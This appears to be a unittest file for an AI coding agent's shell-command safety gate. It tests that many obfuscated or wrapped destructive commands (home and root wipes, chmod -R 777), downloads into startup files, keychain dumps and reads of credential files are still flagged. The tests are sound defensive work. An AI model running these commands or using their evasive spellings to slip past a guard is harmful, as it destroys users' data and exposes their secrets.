# -*- coding: utf-8 -*-
"""同一条危险命令换个写法，判定不能变：$PWD、子外壳、if / for / timeout / xargs / find -exec 包一层、引号拼接、BSD 的开关、输入重定向。

只调判断函数，一条命令都不真跑；走 run_command 那一层时，真执行的那一步换成替身。
这里的命令都是交给 bash 的（windows=False），在哪台电脑上跑这份测试结果都一样；最外层是 Windows 的 cmd 时哪里不同，
见 test_command_guard_shell_rules。
"""
import os
import shlex
import shutil
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from owlagent_engine import tools  # noqa: F401  先导 tools（真实加载顺序）
from owlagent_engine import cmdrules, fsafety, shellscan

HOME = os.path.expanduser("~")
POSIX = os.name != "nt"


def level(cmd, cwd=None):
    return fsafety.classify_command(cmd, cwd, windows=False)


def plan_kind(cmd, cwd=None):
    return fsafety.plan_confirm_kind(cmd, cwd, windows=False)


# 在主目录里跑，等于删掉整个主目录（或者更糟）
WIPES_HOME = [
    # 外壳里的 $PWD、$(pwd) 是命令自己的目录，跟着 cd 走
    'rm -rf "$PWD"', "rm -rf ${PWD}/*", 'rm -rf "$(pwd)"', "rm -rf `pwd`/*", 'rm -rf "$(pwd -P)"', "rm -rf ~+", 'rm -rf "${PWD:?}"', "rm -rf \"$(p''wd)\"",
    'D=$PWD; cd build; rm -rf "$D"', 'D="$(pwd)"; cd build; rm -rf "$D"', "cd build && cd - && rm -rf *", 'cd build; cd "$OLDPWD"; rm -rf *',
    "pushd build; popd; rm -rf *", "bash -c 'rm -rf \"$PWD\"'", "bash -c 'rm -rf *'; cd build", 'find "$PWD" -delete', "D=~; rm -rf -- $D",
    # 子外壳、管道、后台里的 cd 不影响外面；X=值 命令 只对那一条命令有效
    "(cd build); rm -rf *", "cd build | rm -rf *", "cd build & rm -rf *", "echo x | (cd ~; rm -rf *)", "/usr/bin/cd build; rm -rf *", 'X=build true; rm -rf "$X/"',
    # 列出当前目录里的全部再删，和 rm -rf * 一样；掐掉头几个、排除一个也一样
    "ls | xargs rm -rf", "ls -t | tail -n +6 | xargs rm -rf", "ls | grep -v keep | xargs rm -rf", "git ls-files -o | xargs rm -rf", "rm -rf $(ls)",
    'for d in *; do rm -rf "$d"; done', "env -C ./sub rm -rf *",
]
# 不管在哪跑都是灾难
CATASTROPHIC = [
    # find 起点前面的开关：BSD 的可以连写，-f 带路径，GNU 的 -O3、-D 名单
    "find -x ~ -delete", "find -E ~ -delete", "find -s ~ -delete", "find -x / -delete", "find -d ~ -delete", "find -f ~ -delete", "find -O3 ~ -delete",
    "find -xs ~ -delete", "find -xf ~ -delete", "find -f/etc -delete", "find -D tree ~ -delete", "find -L -x -- ~ -delete", "find -x ~ -exec rm -rf {} +",
    "f''ind -x ~ -del''ete", "find build -s ~ -delete",
    # 取反、只筛了其中一支，都等于没筛
    "find ~ ! -name keep -delete", "find ~ -not \\( -name a -o -name b \\) -delete", "find ~ -path x -prune -o -delete", "find ~ -name a -delete -o -delete",
    # 管道喂给 xargs，和 find 自己删是一回事
    "find ~ -print0 | xargs -0 rm -rf", "find ~ -type f | sort | xargs rm", "find -x / | xargs -n 5 rm -f",
    # 复合语句、包装程序、find -exec 里套着的
    "if true; then find / -delete; fi", "timeout 60 find ~ -delete", "timeout 60 chmod -R 777 /usr", "arch -arm64 find ~ -delete", "arch -arch arm64 chown -R me /etc",
    "for i in 1; do find ~ -delete; done", "while true; do chmod -R 777 /etc; done", "! find / -delete", "timeout -k 5 -s KILL 60 find -x ~ -delete",
    "nohup timeout 9 nice -n 5 find ~ -delete", "sudo -uroot find / -delete", "if true; then timeout 5 bash -c 'find ~ -delete'; fi", "busybox find / -delete",
    "env -S 'find / -delete'", "bash <<< 'find / -delete'", "watch -n 5 'find / -delete'", "find . -exec chmod -R 777 /usr \\;", "flock /tmp/l find ~ -delete",
    # 换个名字的同一个程序：GNU 版前面多个 g；macOS 上大小写不分
    "gfind ~ -delete", "grm -rf -- ~", "FIND ~ -delete", "cd /dev && dd if=/dev/zero of=disk2",
    # 没加引号的变量：空的整个消失（cd $没设过 就是 cd），带空白的拆成几个词，值里的 * 照样展开
    "cd $OWL_X && rm -rf *", "cd ${OWL_X} && find . -delete", "cd $OWL_X$OWL_Y && rm -rf *", "cd ${OWL_X:-} && rm -rf *", "pushd $OWL_X && find . -delete",
    'C="rm -rf"; $C ~', "A=r; B=m; $A$B -rf ~", 'DIRS="$HOME /tmp/x"; rm -rf $DIRS', 'X="a $HOME"; rm -rf ./b$X', "D='*'; cd ~ && rm -rf $D", "bash -c 'cd $OWL_X && rm -rf *'",
    'rm -rf $"/"', 'X=build; unset X; rm -rf "$X/"',
    # bash 自己的开关夹在 -c 前后，-o / --rcfile 还带一个值
    "bash -euo pipefail -c 'cd ~ && rm -rf *'", 'bash -euo pipefail -c "find ~ -delete"', "bash -o errexit -c 'find / -delete'", "bash --rcfile x -c 'find ~ -delete'",
    "bash -ce 'find ~ -delete'", "bash -c -e 'find ~ -delete'", "bash -c -- 'find ~ -delete'", "bash +x -c 'find ~ -delete'", "bash -co pipefail 'find ~ -delete'",
    # for 的名单、数组、echo 出来的名字：逐个代进去
    'for d in /*; do rm -rf "$d"; done', 'for d in ~/*; do rm -rf "$d"; done', "for d in build /etc; do rm -rf $d; done", "for d in ~ x; do cd $d && rm -rf *; done",
    'DIRS=(build ~); rm -rf "${DIRS[@]}"', "echo ~ | xargs rm -rf", "printf '%s\\n' build ~ | xargs rm -rf",
    # find 列出来的，换个办法喂给 rm
    "rm -rf $(find ~)", 'find ~ | while read -r d; do rm -rf "$d"; done', 'while read -r d; do rm -rf "$d"; done < <(find ~)', 'for d in $(find ~); do rm -rf "$d"; done',
    'find ~ | xargs -I{} sh -c "rm -rf {}"', "find ~ -print0 | xargs -0 sh -c 'rm -rf \"$@\"' _", "find ~ -exec sh -c 'rm -rf \"$1\"' _ {} \\;",
    # 包装程序自带的换目录开关；套在里面的 sh -c 也跟着换
    "env -C ~ find . -delete", "env -C~ find . -delete", "env -iC ~ find . -delete", "env --chdir=/ find . -delete", "env --chdir / find . -delete", "env --chd=/ find . -delete",
    "env -C ~ rm -rf .", "env -C ~ sh -c 'find . -delete'", "env -C ~ bash -c 'rm -rf *'", "sudo -D / rm -rf .", "sudo -u me env -C / find . -delete", "env -C ~ timeout 5 find . -delete",
    # 从外面读进来的变量，出了括号就不算数；${X:=/} 是真的赋值
    '(source .env); rm -rf "$DIST/cache"', 'rm -rf "$DIST/cache"', 'rm -rf "$DIST"/*', ': "${OWL_D:=/}"; rm -rf "$OWL_D"',
]
# 要确认，但确认后能跑；挂着计划时不必再问
CONFIRM_ONLY = [
    "find -x ./build -delete", "find -E . -name '*.tmp' -delete", "find . -fstype apfs -delete", "find ~ -name a -o -name b -delete", "find ~ -name '*.log' | xargs rm -f",
    'cd proj && rm -rf "$PWD/build"', "export OUT=build; rm -rf $OUT/", 'rm -rf "${OUT:-build}/"', "cd proj; (cd /); rm -rf *", "timeout 60 rm -rf build",
    'git rm -r --cached "$(cat list)"', "find . -name '*.pyc' -print0 | xargs -0 rm -rf", "D=build; rm -rf $D/",
    'cd "$OWL_X" && rm -rf *', 'FLAGS="-r -f"; rm $FLAGS build', "env -C ./sub rm -rf build",
    # 名单就写在命令里，或者看得出是哪个目录里的什么：和 rm -rf build 一样，不必停下来问
    'for d in packages/*; do rm -rf "$d/dist"; done', "for d in a b; do rm -rf $d; done", 'for d in a b c; do rm -rf "$d/build"; done', 'for i in 1 2 3; do rm -rf "out$i"; done',
    "bash -c 'for d in a b; do rm -rf \"$d/dist\"; done'", 'for d in $(ls -d */); do rm -rf "$d/node_modules"; done', 'DIRS=(build dist); rm -rf "${DIRS[@]}"',
    'for ((i=0;i<3;i++)); do rm -rf "out$i/x"; done', 'for p in api web; do (cd "services/$p" && rm -rf *); done',
    'tmp=$(mktemp -d) && cp a "$tmp" && rm -rf "$tmp"', 'T=$(mktemp -d 2>/dev/null || mktemp -d -t x); cd "$T" && rm -rf *',
    'VERSION=$(cat VERSION); rm -rf "dist/$VERSION"', "rm -rf build-$(date +%s)", 'NAME=app; rm -rf "$NAME-$(date +%F)"', 'rm -rf "$(basename $PWD)-old"',
    'SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"; rm -rf "$SCRIPT_DIR/build"', 'cd "$(dirname "$0")/build" && rm -rf *', 'cat pkgs.txt | while read p; do rm -rf "$p/dist"; done',
    "ls | xargs rm -rf", "ls -t | tail -n +6 | xargs rm -rf", "git ls-files -o --exclude-standard | xargs rm -rf", "echo build dist | xargs rm -rf",
    "ls -1d release-* | head -n -5 | xargs rm -rf", "cat pkgs.txt | xargs -I{} rm -rf {}/node_modules",
    "rm -rf $(find . -name __pycache__)", 'for d in $(find . -name node_modules); do rm -rf "$d"; done', 'find . -name dist | while read -r d; do rm -rf "$d"; done',
    "while IFS= read -r -d '' d; do rm -rf \"$d\"; done < <(find . -name dist -print0)", "find . -name dist -print0 | xargs -0 sh -c 'rm -rf \"$@\"' _",
    # 变量是从别处读进来的，或后面才赋值：不能当成空的，那就成了删根下的目录
    'if [ -f .env ]; then . ./.env; fi; rm -rf "$DIST/cache"', '(source .env; rm -rf "$DIST/cache")', "export $(grep -v '^#' .env | xargs) && rm -rf \"$DIST/cache\"",
    'source .env && bash -c "rm -rf $DIST/cache"', '[ -f .env ] && source .env; rm -rf "$DIST/cache"', '{ source .env; }; rm -rf "$DIST/cache"',
    "env $(cat .env | xargs) sh -c 'rm -rf \"$DIST/cache\"'", ': "${DIST:=build}"; rm -rf "$DIST/cache"', 'DIST=(a b); rm -rf "$DIST/cache"', 'printf -v DIST %s build; rm -rf "$DIST/cache"',
    'while getopts d: o; do rm -rf "$o/x"; done', 'mapfile -t A < f; rm -rf "${A[0]}/x"', 'clean() { rm -rf "$DIST/cache"; }; DIST=build; clean',
]
# 删的是哪里算不出来：挂着计划也要问
UNCLEAR = [
    'rm -rf "$(git rev-parse --show-toplevel)"', 'rm -rf "${X%/*}"', 'cd "$(foo)" && rm -rf *', 'cd "$(foo)"; rm -rf ./*', 'cd "$(foo)"; cd ..; rm -rf *',
    'find "$(foo)" -delete', 'cd "$(foo)" && find . -delete', 'find "$(foo)" | xargs rm -rf', "eval 'cd /x'; rm -rf *", 'if a; then rm -r "$1"; fi', 'read d; rm -rf "$d"',
    'rm -rf "$1"', 'rm -rf "$(foo)"/*', 'rm -rf "$HOME/$1"', 'rm -rf "$(foo)/.."', "cat list | xargs rm -rf", "cat list | xargs -I{} rm -rf {}", "rm -rf $(cat list)",
    'for d in $(cat list); do rm -rf "$d"; done', 'cat list | while read d; do rm -rf "$d"/*; done', 'source .env; rm -rf "$OUT_DIR"', 'D=$(foo); E="$D/"; rm -rf "$E"',
    # 后面写死的那截，正好是根下或主目录下的要害
    'rm -rf "$1/etc"', 'rm -rf "$1/Documents"', 'rm -rf "$(foo)/Library/Caches"', 'rm -rf "$(foo)"/l*',
]
HARMLESS = [
    "timeout 30 npm test", "if [ -f a ]; then make; else echo no; fi", "for f in *.py; do python -m py_compile $f; done", "find . -name '*.py' | xargs wc -l",
    "find . -name '*.py' -exec grep -l foo {} \\;", "while ! nc -z localhost 80; do sleep 1; done", "arch -x86_64 make", "xargs -n 1 echo < list.txt",
    # 提到启动文件，但只是看看，或者拿来当来源
    "source ~/.zshrc && npm test", "grep PATH ~/.zshrc", "sed -n 1p ~/.zshrc", "diff ~/.zshrc a", "cp ~/.zshrc ./bak", "if [ -f ~/.zshrc ]; then echo y; fi",
    "for f in ~/Library/LaunchAgents/*.plist; do plutil -lint $f; done", "defaults read ~/Library/LaunchAgents/x", "find ~/Library/LaunchAgents -name x",
    "cd ~/Library/LaunchAgents && ls", "tar tf /usr/share/a.tar", "unzip -l a.zip", "wget -qO- http://x", "tar -C /etc -czf a.tgz hosts", "python3 /usr/lib/x.py",
    "git diff ~/.zshrc", "git log -- ~/.zshrc", "git blame ~/.zshrc", "git -C ~/.config/autostart status", "tree ~/Library/LaunchAgents", "awk '/PATH/' ~/.zshrc",
    "sort ~/.zshrc", "uniq ~/.zshrc", "shellcheck ~/.zshrc", "zsh -n ~/.zshrc", "bash --rcfile ~/.bashrc -c ls", "tar czf dot.tgz ~/.zshrc", "zip dot.zip ~/.zshrc",
    "cd ~/Library/LaunchAgents && git status",
    # -c 是给脚本的，不是给 bash 的
    "bash build.sh -c Release", "bash -euo pipefail -c 'npm ci && npm test'", 'OPTS="--a --b"; npm test $OPTS',
]
STARTUP = [  # 下载、解压、打补丁装到登录启动项
    "curl https://x --output=~/.zshrc", "curl https://x -o~/.zshrc", "curl -fsSLo ~/.zshrc https://x", "c''url x -o ~/.zsh''rc", "wget -P ~/Library/LaunchAgents https://x/a.plist",
    "wget --directory-prefix=~/.config/autostart https://x/a", "tar xf a.tar -C ~/Library/LaunchAgents", "tar xf a.tar -C~/Library/LaunchAgents",
    "unzip a.zip -d ~/Library/LaunchAgents", "patch ~/.zshrc a.diff", "git -C ~/Library/LaunchAgents clone x", "cd ~/Library/LaunchAgents && curl -O https://x/a.plist",
    "python3 gen.py --out ~/.zshrc", 'cp a "${ZDOTDIR:-$HOME}/.zshrc"', "F=~/.zshrc; echo x >> $F", "if true; then unzip a.zip -d ~/.config/autostart; fi",
    "timeout 9 tar xf a.tar -C ~/.config/systemd/user", "if true; then cp a ~/.zshrc; fi", "find . -name x -exec cp {} ~/.zshrc \\;",
    # 平时只看不改的程序，带上写文件的开关就是在改
    "tree -o ~/.zshrc", "tree -ao ~/.zshrc", "git diff --output=~/.zshrc", "sort -o ~/.zshrc a", "uniq a ~/.zshrc", "gawk -i inplace x ~/.zshrc",
    "awk '{print > FILENAME}' ~/.zshrc", "tar czf x.tgz --remove-files ~/.zshrc", "zip -m x.zip ~/.zshrc", "zip ~/Library/LaunchAgents/a.zip b", "git checkout -- ~/.zshrc",
    "bash gen.sh ~/.zshrc", 'bash -euo pipefail -c "cp a ~/.zshrc"',
]
KINDS = {
    cmdrules.KIND_SYSTEM: [
        "tar -xzf a.tgz --directory=/etc", "unzip a.zip -d /usr/share/x", "cd /etc && tar xf a.tar", "cd /etc && wget http://h/hosts", "patch /etc/hosts a",
        "tar czf /etc/a.tgz .", "cp --target-directory=/etc a", "7z x a.7z -o/etc", "for i in 1 2; do launchctl load x; done", "arch -arm64 launchctl unload x",
        "find . -name x -exec cp {} /etc/x \\;", "bash <<< 'launchctl load x'", "LaunchCtl load x", "until false; do defaults write a b; done",
        "bash -o errexit -c 'launchctl load x'", "env -C /etc cp a hosts",
    ],
    cmdrules.KIND_ADMIN: ["if true; then sudo ls; fi", "timeout 5 sudo ls", "s''udo ls", "SUDO ls", "find . -exec sudo ls {} \\;", "for i in 1; do doas ls; done",
                          'bash -euo pipefail -c "sudo ls"', "bash --rcfile x -c 'sudo ls'", "zsh -o extendedglob -c 'sudo ls'", "bash -ce 'sudo ls'", "sh -cx 'sudo ls'",
                          "bash -c -e 'sudo ls'", "bash -c -- 'sudo ls'", "bash +x -c 'sudo ls'", 'X="sudo ls"; $X'],
    cmdrules.KIND_EGRESS: [
        "timeout 30 ssh u@h ls", "xargs -I{} ssh {} ls", "! ssh u@h", "timeout --signal KILL -k 5 9 ssh h", "xargs -0 -n 1 -P 4 ssh h", "watch -n5 'ssh h ls'",
        "flock -w 5 /tmp/l ssh h", "flock /tmp/l -c 'ssh h'", "chroot /mnt ssh h", "setarch x86_64 -R ssh h", "if a; then b; else ssh h; fi", "{ ssh h; }",
        "case x in a) ssh h;; esac", "env -S 'ssh h ls'", "find . -exec sh -c 'ssh h' \\;", "if a; then b; elif ssh h; then c; fi",
        'bash -euo pipefail -c "ssh h ls"', "bash -O extglob -c 'ssh h'", 'S="ssh h"; $S ls',
    ],
    cmdrules.KIND_SECRET: ["while true; do security dump-keychain; done", "timeout 5 security dump-keychain", "bash -e -o pipefail -c 'security dump-keychain'"],
    cmdrules.KIND_UNCLEAR: UNCLEAR,
}


class TestClassify(unittest.TestCase):
    def test_wiping_home_under_any_spelling(self):
        for cmd in WIPES_HOME:
            with self.subTest(cmd=cmd):
                self.assertEqual(level(cmd, HOME), "catastrophic")

    def test_disasters_under_any_spelling(self):
        for cmd in CATASTROPHIC:
            with self.subTest(cmd=cmd):
                self.assertEqual(level(cmd), "catastrophic")

    def test_a_wrapper_never_lowers_the_verdict(self):
        """包一层之后的判定，和单独写出来一样重。"""
        shells = ("if true; then %s; fi", "for i in 1; do %s; done", "while a; do %s; done", "! %s", "timeout 60 %s", "arch -arm64 %s", "nohup %s", "a && ( %s )",
                  "{ %s; }", "time %s", "sudo %s", "env A=1 %s", "xargs -n 1 %s", "find . -name x -exec %s \\;", "true | %s")
        for bare in ("find ~ -delete", "chmod -R 777 /usr"):
            for shell in shells:
                self.assertEqual(level(shell % bare), "catastrophic", shell % bare)
        for bare, kind in (("launchctl load x", cmdrules.KIND_SYSTEM), ("ssh h", cmdrules.KIND_EGRESS), ("security dump-keychain", cmdrules.KIND_SECRET)):
            for shell in shells:
                self.assertEqual(plan_kind(shell % bare), kind, shell % bare)

    def test_ordinary_cleanup_only_needs_confirmation(self):
        with tempfile.TemporaryDirectory() as ws:
            for cmd in CONFIRM_ONLY:
                with self.subTest(cmd=cmd):
                    self.assertEqual(level(cmd, ws), "dangerous")
                    self.assertEqual(plan_kind(cmd, ws), "", "挂着计划时照旧直接跑")

    def test_harmless_commands_are_left_alone(self):
        for cmd in HARMLESS:
            with self.subTest(cmd=cmd):
                self.assertEqual(level(cmd), "ok")
                self.assertEqual(plan_kind(cmd), "")

    def test_a_home_with_a_space_in_its_path(self):
        """没加引号时 bash 会把它拆成两半，两种读法都算，取更重的。"""
        with mock.patch.dict(os.environ, {"HOME": "/opt/my home", "USERPROFILE": "/opt/my home"}):
            for cmd in ("rm -rf $HOME", "rm -rf $HOME/*", "D=$HOME; rm -rf $D", "cd $HOME && rm -rf *", "find $HOME -delete", "cd $OWL_X && rm -rf *", "rm -rf ~"):
                self.assertEqual(level(cmd, "/w/proj"), "catastrophic", cmd)
            self.assertEqual(level('rm -rf "$HOME/.cache/x"', "/w/proj"), "dangerous")

    def test_plan_still_asks_and_says_why(self):
        kinds = dict(KINDS)
        if POSIX:  # 登录启动文件的规则只管 macOS / Linux
            kinds[cmdrules.KIND_SYSTEM] = KINDS[cmdrules.KIND_SYSTEM] + STARTUP
        with tempfile.TemporaryDirectory() as ws:
            for kind, cmds in kinds.items():
                for cmd in cmds:
                    with self.subTest(cmd=cmd):
                        self.assertEqual(plan_kind(cmd, ws), kind)

    def test_pwd_is_the_directory_of_the_command_not_of_the_engine(self):
        spellings = ('rm -rf "$PWD"', "rm -rf ${PWD}/*", 'rm -rf "$(pwd)"', "rm -rf `pwd`", 'find "$PWD" -delete', "find ~+ -delete")
        with tempfile.TemporaryDirectory() as ws, mock.patch.dict(os.environ, {"PWD": ws}):
            for cmd in spellings:
                self.assertEqual(level(cmd, HOME), "catastrophic", cmd)
                self.assertEqual(level(cmd, ws), "dangerous", cmd)
                self.assertEqual(plan_kind(cmd, ws), "", "目录是知道的，挂着计划不必再问：" + cmd)
        with mock.patch.dict(os.environ):
            os.environ.pop("PWD", None)      # 引擎环境里没有 PWD 时，不能把 "$PWD/build" 当成 /build
            for here in (None, os.path.join(HOME, "proj")):
                self.assertEqual(level('rm -rf "$PWD/build"', here), "dangerous", here)
            self.assertEqual(plan_kind('rm -rf "$PWD"'), cmdrules.KIND_UNCLEAR, "不知道在哪个目录里跑：要问")

    def test_windows_cd_switch(self):
        """cd /d D:\\项目：/d 是开关，不是「进到 /d 目录」。原先被判成清空一级目录，确认了也不给跑。"""
        for cmd in ("cd /d D:\\proj\\build && rm -rf *", "cd /d D:\\proj\\build && rm -rf ./*", "cd /D D:\\proj\\build && rm -rf .", "pushd D:\\a\\b && rm -rf ./*",
                    'cd /d "D:\\my proj" && rm -rf *', "cd /d D:/proj && rm -rf *"):
            self.assertEqual(level(cmd, HOME), "dangerous", cmd)
            self.assertEqual(plan_kind(cmd, HOME), "", cmd)
        for cmd in ("cd / && rm -rf *", "cd /d && rm -rf *"):
            self.assertEqual(level(cmd, HOME), "catastrophic", cmd + "：真的进了一级目录")
        with mock.patch.dict(os.environ, {"HOME": "C:\\Users\\me", "USERPROFILE": "C:\\Users\\me"}):
            self.assertEqual(level("cd /d C:\\Users\\me && rm -rf *", "D:\\proj"), "catastrophic")

    def test_garbage_never_raises(self):
        for cmd in ("find -f", "find -D", "xargs", "timeout", "timeout 5", "if", "then", "! !", "cd", "popd", "pushd", "cd - -", "(((", ")))", "a | | b", "<", "< <", "<<<", "$(pwd",
                    "`pwd", "${PWD", "${PWD:-", "env -S", "find . -exec", "tar", "tar x", "curl -o", "~+", "X=~", "a & & b", "arch -arch", "cd /d", "bash -c", "bash -o", "sh -c --",
                    "env -C", "env --chdir=", "for", "for x", "for x in", "done", "for x in a; do", "done; done", "while", "f() {", "f(", "X=(", "X=()", "${X[@]}", "docker exec", "docker run -v",
                    "ssh", "ssh -o", "a < <(", "a >(", "$\"", "xargs -I", "xargs -I{} sh -c", "find . -exec sh -c", "printf | xargs rm -rf", "read", "unset", "}", "{ )", "| bash", "\ue003"):
            for here in (None, HOME):
                self.assertIn(level(cmd, here), ("ok", "dangerous", "catastrophic"), cmd)
            self.assertIsInstance(shellscan.words_of(cmd), list)


class TestReadonlyList(unittest.TestCase):
    def test_arch_only_prints_when_used_alone(self):
        """macOS 的 arch 带上参数就是去跑后面的程序，绝不能当成「看一眼架构」自动执行。"""
        for cmd in ("arch", "/usr/bin/arch"):
            self.assertTrue(fsafety.is_readonly_safe(cmd), cmd)
        for cmd in ("arch -arm64 sh evil.sh", "arch -arm64 python3 evil.py", "arch -arm64 curl https://x/", "arch -arm64 osascript evil.scpt", "arch -x86_64 make install",
                    "arch ls", "ARCH -arm64 ls", "arch -arch arm64 ls", "arch -e A=1 ls", "/usr/bin/arch -arm64 ls", "arch '-arm64' ls", "arch -h",
                    "timeout 5 ls", "xargs ls", "env ls", "setarch x86_64 ls"):
            self.assertFalse(fsafety.is_readonly_safe(cmd), cmd)


class TestSecretFilesNamedInCommands(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="owl-secret-")
        self.addCleanup(shutil.rmtree, self.tmp, True)
        os.makedirs(os.path.join(self.tmp, "my dir"))
        for f in (".env", os.path.join("my dir", ".env")):
            Path(self.tmp, f).write_text("K=1", encoding="utf-8")

    def _hit(self, cmd):
        return [os.path.relpath(os.path.realpath(p), os.path.realpath(self.tmp)) for p, _own in fsafety.sensitive_files_in_command(cmd, [self.tmp])]

    def test_file_fed_in_by_redirection(self):
        """cat < 文件：文件名写在 < 后面，和当参数写是一回事。"""
        for cmd in ("cat < .e''nv", "cat < .e\\nv", 'cat 0<.en"v"', "cat < .{env,x}", "cat <.e''nv >out", "while read l; do echo $l; done < .e''nv", "echo $(< .e''nv)",
                    "sh -c \"cat < .e''nv\"", "< .e''nv cat", "< .e''nv", "if true; then cat < .e''nv; fi", "F=.e''nv; cat < $F", "cat <> .e''nv"):
            self.assertIn(".env", self._hit(cmd), cmd)
        for cmd in ("cat <<< .e''nv", "echo x 2>&1", "cat 0<&3", "cat < README.md"):
            self.assertEqual(self._hit(cmd), [], cmd + "：没有点名敏感文件")

    def test_pwd_means_the_directory_of_the_command(self):
        elsewhere = tempfile.mkdtemp(prefix="owl-pwd-")
        self.addCleanup(shutil.rmtree, elsewhere, True)
        with mock.patch.dict(os.environ, {"PWD": elsewhere}):
            for cmd in ('cat "$PWD/.env"', "cat ${PWD}/.env", 'cat "$(pwd)/.env"', "cat `pwd`/.env", "cat < $PWD/.e''nv", "cat ~+/.env", "F=$PWD/.env; cat $F",
                        'cd "my dir" && cd .. && cat "$PWD/.env"', "sh -c 'cat $PWD/.env'", "timeout 5 cat \"$(p''wd)/.env\"", "cat --file=$PWD/.env"):
                self.assertIn(".env", self._hit(cmd), cmd)
            self.assertIn(os.path.join("my dir", ".env"), self._hit('cd "my dir" && cat "$PWD/.env"'))
            Path(elsewhere, ".env").write_text("K=1", encoding="utf-8")
            os.remove(os.path.join(self.tmp, ".env"))
            self.assertEqual(self._hit('cat "$PWD/.env"'), [], "引擎进程自己的目录不相干，不能拿来判")


class TestToolDecision(unittest.TestCase):
    """走 run_command 这一层。真执行那步用替身，只记下「会跑哪条」。"""

    def setUp(self):
        self.ws = os.path.realpath(tempfile.mkdtemp(prefix="owl-cmdws-"))
        self.addCleanup(shutil.rmtree, self.ws, True)
        env = mock.patch.dict(os.environ, {"OWLAGENT_FS_ROOT": self.ws, "OWLAGENT_APP_DATA": os.path.join(self.ws, "_ad")})
        env.start()
        self.addCleanup(env.stop)
        self.ran = []
        for name, value in (("_run_shell", lambda cmd, args: self.ran.append(cmd) or "RAN"), ("_LAST_CWD", ""), ("_ATTENDED", True), ("_CONFIRMED_SHELL", None)):
            p = mock.patch.object(tools, name, value)
            p.start()
            self.addCleanup(p.stop)
        plan = list(tools._CODING_PLAN)
        self.addCleanup(lambda: tools._CODING_PLAN.__setitem__(slice(None), plan))
        tools._CODING_PLAN[:] = [{"text": "进行中", "status": "doing"}]

    def test_arch_cannot_smuggle_a_program_past_the_gate(self):
        tools._CODING_PLAN[:] = []
        for attended in (True, False):
            tools._ATTENDED = attended
            self.assertNotEqual(tools.tool_run_command({"command": "arch -arm64 sh evil.sh"}), "RAN")
        self.assertEqual(self.ran, [], "没人点头，一个字都不许跑")
        self.assertEqual(tools.tool_run_command({"command": "arch"}), "RAN")

    @mock.patch.dict(os.environ, {"OWLAGENT_DATA_ROOTS": ""})
    def test_product_credentials_are_refused_however_they_are_spelled(self):
        """账号库这类：挂着计划也好、刚确认过也好，一律不跑。"""
        data = os.path.join(self.ws, "_ad")
        os.makedirs(data)
        Path(data, "users.json").write_text("{}", encoding="utf-8")
        for cmd in ("cat < %s/user''s.json", "cd %s && cat \"$PWD/users.json\"", "cd %s && cat < $(pwd)/user''s.json", "if true; then cat < %s/users.jso''n; fi",
                    '(cd %s; timeout 5 cat "${PWD}/users.json")'):
            cmd = cmd % shlex.quote(Path(data).as_posix())
            tools._CONFIRMED_SHELL = cmd
            self.assertIn("任何情况下都不读", str(tools.tool_run_command({"command": cmd})), cmd)
        self.assertEqual(self.ran, [])

    def test_product_credentials_in_each_explicit_data_root_are_refused(self):
        """显式多根优先于 APP_DATA。每个根都要检查，即使调用方已经确认过命令。"""
        roots = [Path(self.ws, name) for name in ("data-a", "data B")]
        with mock.patch.dict(os.environ, {"OWLAGENT_DATA_ROOTS": os.pathsep.join(map(str, roots))}):
            for root in roots:
                root.mkdir()
                path = root / "users.json"
                path.write_text("{}", encoding="utf-8")
                self.assertTrue(fsafety.is_sensitive_data_root(path))
                cmd = f'cat < "{path.as_posix()}"'
                tools._CONFIRMED_SHELL = cmd
                self.assertIn("任何情况下都不读", str(tools.tool_run_command({"command": cmd})), cmd)
            self.assertFalse(fsafety.is_sensitive_data_root(Path(self.ws, "_ad", "users.json")))
        self.assertEqual(self.ran, [])

    def test_unclear_target_asks_and_a_known_one_does_not(self):
        out = tools.tool_run_command({"command": 'rm -rf "$(git rev-parse --show-toplevel)"'})
        self.assertIn(cmdrules.KIND_UNCLEAR, out["side"]["confirm"]["risk"], "算不出删的是哪，挂着计划也要问")
        self.assertEqual(self.ran, [])
        self.assertEqual(tools.tool_run_command({"command": 'rm -rf "$PWD/build"'}), "RAN", "工作区里的构建目录，照旧直接跑")

    if POSIX:
        def test_wiping_home_is_refused_while_a_plan_is_running(self):
            for cmd in ('rm -rf "$PWD"', 'rm -rf "$(pwd)"/*', "find -x ~ -delete", "timeout 60 find ~ -delete"):
                self.assertIn("灾难", tools.tool_run_command({"command": cmd, "cwd": HOME}), cmd)
            self.assertEqual(self.ran, [])


class TestGitPush(unittest.TestCase):
    """推送就是对外发布，git 和 push 之间夹着全局选项也一样要确认。"""

    def test_global_options_do_not_hide_a_push(self):
        for cmd in ("git push", "git -C /a/b push", 'git -C "a b" push origin', "git -c user.name=x push", "git --git-dir x/.git push",
                    "git --git-dir=x --work-tree=y push", "git --no-pager -C x push --force"):
            self.assertTrue(fsafety.plan_confirm_kind(cmd, None), cmd)
        for cmd in ("git stash push", "git -C a status", "git -C push status", "git -C a log --grep push", "git commit -m push"):
            self.assertFalse(fsafety.plan_confirm_kind(cmd, None), cmd)

    def test_a_long_command_does_not_hang_the_check(self):
        started = time.perf_counter()
        for unit in ("-C ", "--git-dir ", "-x ", "--a=b "):
            fsafety.plan_confirm_kind("git " + unit * 300 + "x", None)
        self.assertLess(time.perf_counter() - started, 5)

if __name__ == "__main__":
    unittest.main()
